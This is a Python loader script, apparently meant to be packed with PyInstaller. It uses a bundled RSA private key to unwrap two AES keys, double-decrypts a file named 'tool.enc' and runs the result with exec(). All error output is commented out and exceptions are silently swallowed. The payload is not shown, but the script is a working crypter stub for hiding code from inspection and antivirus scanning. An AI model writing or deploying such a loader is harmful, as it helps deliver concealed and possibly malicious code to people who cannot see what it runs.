from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import unpad
import base64
import os
import sys

def decrypt_and_execute(enc_file_path, key_file_path):
    try:
        base_path = getattr(sys, '_MEIPASS', os.path.dirname(os.path.abspath(__file__)))

        enc_file_path = os.path.join(base_path, enc_file_path)
        key_file_path = os.path.join(base_path, key_file_path)
        private_key_path = os.path.join(base_path, 'private.pem')

        if not os.path.exists(private_key_path):
            # print(f"Error: Missing private key file at {private_key_path}")
            return

        with open(private_key_path, 'rb') as priv_file:
            private_key = RSA.import_key(priv_file.read())

        if not os.path.exists(key_file_path):
            # print(f"Error: Missing key file at {key_file_path}")
            return

        with open(key_file_path, 'rb') as key_file:
            encrypted_keys = key_file.readlines()
        encrypted_key1 = base64.b64decode(encrypted_keys[0])
        encrypted_key2 = base64.b64decode(encrypted_keys[1])

        cipher_rsa = PKCS1_OAEP.new(private_key)
        key1 = cipher_rsa.decrypt(encrypted_key1)
        key2 = cipher_rsa.decrypt(encrypted_key2)

        if not os.path.exists(enc_file_path):
            # print(f"Error: Missing encrypted file at {enc_file_path}")
            return

        with open(enc_file_path, 'rb') as enc_file:
            encrypted_data = enc_file.read()

        cipher2 = AES.new(key2, AES.MODE_ECB)
        decrypted1 = unpad(cipher2.decrypt(encrypted_data), AES.block_size)

        cipher1 = AES.new(key1, AES.MODE_ECB)
        decrypted_data = unpad(cipher1.decrypt(decrypted1), AES.block_size)

        # print("Loading...")

        global_namespace = globals().copy()
        global_namespace.update({
            'os': __import__('os'),
            'sys': __import__('sys'),
        })

        exec(decrypted_data.decode('utf-8'), global_namespace)

    except Exception as e:
        # print(f"Error: An exception occurred - {str(e)}")
        pass

decrypt_and_execute('tool.enc', 'keys_encrypted.key')